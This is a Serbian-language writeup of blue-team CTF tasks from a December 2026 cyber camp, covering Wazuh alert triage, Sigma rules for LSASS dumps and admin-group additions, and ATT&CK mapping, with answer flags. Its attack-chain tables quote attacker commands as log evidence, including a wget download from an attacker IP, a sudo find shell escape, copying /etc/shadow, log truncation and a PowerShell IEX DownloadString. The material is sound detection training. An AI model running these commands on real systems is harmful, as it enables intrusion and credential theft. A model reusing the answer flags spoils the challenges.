# Dan 1 — Blue team / SOC

**HUB201 Winter Cyber Camp · 14–18. decembar 2026 · Beograd**  
Napredni trek · zvanični writeup

Detekcija i analiza napada iz ugla SOC-a: čitanje logova, alerti i trijaža. Zadaci dana (S1–S3) i bonus (BN1*).

---

## S1 · Trijaža u Wazuh-u
**200 poena** · Blue team / SOC

**Zadatak.** U firmi Primer d.o.o. desio se upad. SOC ti je dao izvoz svih Wazuh alarma iz tog dana: nekoliko stotina alarma, od kojih je većina svakodnevni šum. Uradi trijažu i pronađi gde je napad počeo.

**Fajlovi:** `README.txt`, `alerts.json`

### Rešenje

korak po korak

- Alarma je ~471; filtriraj po nivou (level >= 10) da odsečeš internet šum: WEB01 ima ceo dan sshd/web skeniranja sa interneta (nivo 10) — to NIJE upad.

- Na WS-124 se vidi jezgro napada: enkodovani PowerShell (-enc, 100210), konekcija ka spolja, kreiranje naloga (net.exe, 100212/60109), dodavanje u Administrators (100213/60154), pa LSASS dump (rundll32 + comsvcs.dll, 100220, nivo 15).

- Vrati se unazad na WS-124: prvi alarm tog niza je RDP prijava korisnika PRIMER\jelena.markovic (rule 92653, logonType 10) sa VPN adrese 192.0.2.222, u 05:48:28 UTC.

- To je početak upada: vreme 05:48, host WS-124. (Prelaz na FS01 i otpremanje su namerno van S1 — to traže D1 i D2 na Danu 4.)

Lanac (UTC, orijentacija): 05:09 password spraying → 05:34 prva uspešna prijava → 05:48 RDP na WS-124 → 05:53 encoded PowerShell → 06:01 nalog → 06:03 Administrators → 06:12 LSASS dump.

Napadačka VPN adresa 192.0.2.222, probijeni nalog jelena.markovic, backdoor nalog svc_update6.

**Odgovor:** `05:48,WS-124`

---

## S2 · Sigma pravilo
**200 poena** · Blue team / SOC

**Zadatak.** Napadač je u firmi Primer napravio lokalni nalog i dodao ga u grupu Administrators, da bi zadržao pristup. Napiši Sigma pravilo koje bi to sledeći put odmah prijavilo, a da IT službu ne zatrpa lažnim uzbunama.

### Rešenje

Napredni, Dan 1. Sigma zadatak: napiši pravilo koje hvata trenutak kada je lokalni nalog dodat u lokalnu grupu Administrators (korak napada sa WS-124: backdoor nalog svc_update6 kod žrtve jelena.markovic). Pravilo prolazi ako pogodi bar jedan ciljni događaj napada (ima ih 5) i nijedan benigni; `logsource` mora postojati u test podacima.

Odgovor: nema jedan flag — predaje se Sigma pravilo; proverava ga sigma_check.

Referentno pravilo A (process_creation — komandna linija)

```yaml
title: Nalog dodat u lokalne administratore (komandna linija)
logsource:
  product: windows
  category: process_creation
detection:
  selection_net:
    CommandLine|contains|all: ['localgroup', 'administrators', '/add']
  selection_ps:
    CommandLine|contains|all: ['Add-LocalGroupMember', 'Administrators']
  condition: 1 of selection_*
level: high
```

Referentno pravilo B (Security 4732 — član dodat u grupu)

```yaml
logsource: { product: windows, service: security }
detection:
  selection: { EventID: 4732, TargetSid: 'S-1-5-32-544' }
  condition: selection
```

(umesto TargetSid može TargetUserName: Administrators)

Zašto radi

- Dodavanje u administratore se vidi ili kao komanda (`net localgroup administrators <nalog> /add`, ili PowerShell `Add-LocalGroupMember`), ili kao Windows Security događaj 4732 sa ciljnom grupom Administrators (SID S-1-5-32-544). Svaki od ta dva pristupa je prihvatljiv.

**Odgovor:** `nema jedan flag — predaje se Sigma pravilo; proverava ga sigma_check.`

---

## S3 · Mapiranje
**200 poena** · Blue team / SOC

**Zadatak.** Niz alarma mapira na ATT&CK taktike i tehnike (ID).

### Rešenje

korak po korak

- Filtriraj alarme na nivo >= 10 (ostalo je šum) i poređaj ih po vremenu.

- Svaki takav alarm mapiraj na tehniku:

 1. T1110.001 Brute Force: Password Guessing — nalet neuspelih prijava pa uspeh (SSH brute na nalog jenkins).

 2. T1078.003 Valid Accounts: Local Accounts — prijava važećim (probijenim) lokalnim nalogom.

 3. T1059.004 Command and Scripting Interpreter: Unix Shell — izvršavanje komandi kroz shell.

 4. T1053.003 Scheduled Task/Job: Cron — postojanost preko cron zadatka.

 5. T1136.001 Create Account: Local Account — kreiranje novog lokalnog naloga.

Zašto baš ovako

- Zadatak uči da se SIEM alarm prevede u jezik ATT&CK-a: ne „šta je alat uradio”, nego „koja je tehnika”. Zato se u S1 izvozu namerno izostavlja rule.mitre — da ne oda odgovore ovog zadatka.

**Odgovor:** `T1110.001,T1078.003,T1059.004,T1053.003,T1136.001`

---

## BN1B · Ko čita LSASS
**200 poena** · Detekcija · težina: srednje · ATT&CK: T1003.001, T1036.005

**Zadatak.** Na fajl serveru FS02 firme Uzorak d.o.o. neko je pročitao memoriju procesa lsass.exe: tu Windows drži heševe i Kerberos tikete prijavljenih korisnika, pa je dump LSASS-a omiljeni korak pre širenja po mreži. SOC pravilo koje gleda komandnu liniju (rundll32 + comsvcs.dll) ćutalo je, jer je napadač ovde koristio drugi alat, preimenovan i spušten u folder sa imenom bezazlenog programa.

### Rešenje

**Traženi korak:** FS02, 2026-12-11 09:20:44, `C:\ProgramData\VMware\vmtoolsd.exe` (preimenovan procdump) otvara `C:\Windows\system32\lsass.exe` sa `GrantedAccess 0x1FFFFF`, u CallTrace je `dbghelp.dll`. Pravi VMware Tools je `C:\Program Files\VMware\VMware Tools\vmtoolsd.exe` i otvara lsass sa `0x1410`.

#### Rešenja koja prolaze

- **Prava + izuzeci po punoj putanji**: lsass + `0x1FFFFF`, bez Defender-a (`C:\ProgramData\Microsoft\Windows Defender\Platform...\MsMpEng.exe`) i `wininit.exe` (pri restartu).

- **CallTrace:** `TargetImage|endswith: '\lsass.exe'` i `CallTrace|contains: ['dbghelp.dll', 'dbgcore.dll', 'comsvcs.dll']`.

#### Šta ne prolazi (i zašto)

- lsass + `0x1FFFFF` bez izuzetaka: 14 lažnih uzbuna (Defender, wininit) na običan dan.

- Izuzeci po imenu (`SourceImage|endswith: '\vmtoolsd.exe'` itd.): ne hvata napad – napadačev alat se zove vmtoolsd.exe.

- Samo `CallTrace|contains: dbghelp.dll` bez lsass: lažna uzbuna na IT-jev procdump `w3wp.exe` (SRV-APP02, 11:03).

- Poznata osobina provere na sajtu: vrednost uz `startswith`/`contains` koja se završava jednom kosom crtom (`'...\Windows Defender\'`) ne pogađa ništa (provera dodaje `*` posle `\`, pa je to `\*` = zvezdica kao znak). Rešenje: bez kose crte na kraju ili sa dve (`\\`). Napomena je i u opisu izazova.

---

## BN1C · Sedam koraka
**200 poena** · SOC · težina: srednje · ATT&CK: T1190, T1505.003, T1105, T1548.003, T1003.008, T1098.004, T1070.002

**Zadatak.** Uzorak d.o.o. ima pet Linux servera pod Wazuh-om. U subotu je javni portal uz-portal01 napadnut sa interneta. U alerts.log su svi alarmi tog dana sa svih pet servera, jedan po redu: vreme (UTC), host, nivo, pravilo, grupe, adresa i opis. Za razliku od zadatka S3, napad ovde nije samo među najvišim nivoima: neki njegovi koraci su alarmi nivoa 7 i 8, a ista pravila se tog dana oglašavaju i na bezazlenim stvarima.

**Fajlovi:** `alerts.log` (36 KB)

### Rešenje

**Flag:** `T1190,T1505,T1105,T1548,T1003,T1098,T1070` (normalize `attack_ids`: prihvata se i bilo koja podtehnika, redosled je bitan).

| Vreme (UTC) | Nivo | Alarm na uz-portal01 | Tehnika |
|---|---|---|---|
| 10:14:03 | 12 | command injection u `/api/v1/ping` sa 203.0.113.77 | T1190 Exploit Public-Facing Application |
| 10:16:40 | 7 | novi `uploads/.thumb.php` (vlasnik www-data) | T1505.003 Web Shell |
| 10:21:12 | 8 | `wget http://203.0.113.77/lp.sh -O /tmp/.x/lp.sh` | T1105 Ingress Tool Transfer |
| 10:29:47 | 10 | sudo NOPASSWD `find ... -exec /bin/sh -p` | T1548.003 Sudo and Sudo Caching |
| 10:31:15 | 10 | `cp /etc/shadow /tmp/.x/s.txt` | T1003.008 /etc/passwd and /etc/shadow |
| 10:34:02 | 8 | `/root/.ssh/authorized_keys` izmenio `/bin/sh` | T1098.004 SSH Authorized Keys |
| 10:38:50 | 9 | `truncate -s 0` access.log i auth.log | T1070.002 Clear Linux or Mac System Logs |

#### Zamke

- Samo nivoi ≥ 10 (kao u S3) daju 2 od 7 koraka plus šum (skeneri na portalu, brute force na uz-mail01).

- Isto pravilo, nije napad: authorized_keys na uz-git01 (mrakic, vim, 09:07); „Log file size reduced” od logrotate u ponoć; `sudo find` backup posla na uz-db02.

- `wget` je preuzimanje alata (T1105), ne T1059: komanda nije pokrenula preuzeti fajl (u S3 je `curl | bash` bio T1059).

**Odgovor:** `T1190,T1505.003,T1105,T1548.003,T1003.008,T1098.004,T1070.002`

---

## BN1A · Nulti pacijent
**300 poena** · SOC · težina: teško · ATT&CK: T1566.001, T1218.005, T1047, T1003.001

**Zadatak.** U petak ujutro Wazuh u firmi Uzorak d.o.o. podigao je alarme najvišeg nivoa sa aplikacionog servera SRV-APP02: neko je izvukao lozinke iz memorije (LSASS), a ubrzo zatim je na kontroleru domena napravljen novi administrator domena. Šef SOC-a kaže da server nije bio prva žrtva: napadač je do njega stigao odnekud iz mreže, a pravo pitanje je odakle i od kada je unutra.

**Fajlovi:** `README.txt` (3 KB), `alerts.json` (521 KB)

### Rešenje

**Flag:** `07:46,WS-217` (normalize `time_host`: redosled, datum, sekunde i domen se ne gledaju; prihvata se i vreme iz `systemTime`, isti minut).

#### Lanac

| Vreme (UTC) | Host | Nivo | Šta |
|---|---|---|---|
| 07:46:12 | WS-217 | 8 | WINWORD.EXE (prilog iz Outlook-a `Racun_2026-11.docm`) pokreće `mshta.exe http://198.51.100.23/racun_2026-11.hta` ← **prvi alarm napada** |
| 07:46:14 | WS-217 | 6 | mshta se javlja na 198.51.100.23:80 |
| 07:46:41 | WS-217 | 9 | mshta pokreće `powershell -nop -w hidden -c IEX(... DownloadString('http://198.51.100.23/s'))` |
| 07:46:43 | WS-217 | 8 | PowerShell ka 198.51.100.23 |
| 07:48:03 | WS-217 | 7 | zakazani zadatak „OneDrive Sync Check” → `%TEMP%\odsync.exe` (lažni OneDrive) |
| 07:55–07:57 | WS-217 | 6–7 | `whoami /all`, `nltest /dclist`, `net group "Domain Admins" /domain` |
| 08:11:31 | WS-217 | 7 | `findstr /s /i /m "password lozinka" \\FS02\IT$\skripte\*.ps1` (lozinka it.admin u skripti) |
| 08:33:58 | SRV-APP02 | 3 | prijava 4624, logonType 3, **NTLM**, it.admin sa **10.20.1.164** (= WS-217) |
| 08:34–08:36 | SRV-APP02 | 12–15 | wmiexec (`cmd.exe /Q /c ... 1> \\127.0.0.1\ADMIN$\__...`), LSASS dump `comsvcs.dll, #24` |
| 08:41:22 | SRV-APP02 | 12 | servis `PerfSvcHost` iz `C:\Windows\Temp` |
| 08:52–08:53 | DC01 | 3–12 | it.admin sa SRV-APP02, nalog `svc_backup2` u Domain Admins |

#### Kako se dolazi do odgovora

- Najviši nivoi su na SRV-APP02 (08:34+) i DC01: to je **posledica**, ne početak (česta greška: `08:34,SRV-APP02`).

- Prijava it.admin na SRV-APP02 u 08:33:58 je mrežna, NTLM, sa 10.20.1.164; it.admin inače dolazi sa WS-IT02 (10.20.1.250, Kerberos).

- `agent.ip == "10.20.1.164"` → WS-217 (radne stanice imaju DHCP adrese, broj u imenu ne pomaže).

- Na WS-217 unazad: findstr → discovery → schtasks → PowerShell (roditelj mshta) → mshta (roditelj WINWORD) u **07:46**. Prijava marija.lazic u 07:29 (logonType 2) je dolazak na posao.

#### Zamke

- **WS-205, 07:18** – isto pravilo 100241 (Office pokreće proces), ali to je makro putnih naloga koji kopira fajl na `\\FS02\finansije`; nema mreže ka spolja ni nastavka. Odgovor `07:18,WS-205` je pogrešan.

- **FS02, 06:57** – nivo 10 „Multiple Windows logon failures”: korisnik sa WS-221 kuca pogrešnu lozinku, pa uspe.

- WEB02 – SSH brute force i skeneri ceo dan (nivo 10).

- Zakazani zadaci updatera (Google/Adobe/Edge) – isto pravilo kao napadačev zadatak.

**Odgovor:** `07:46,WS-217`
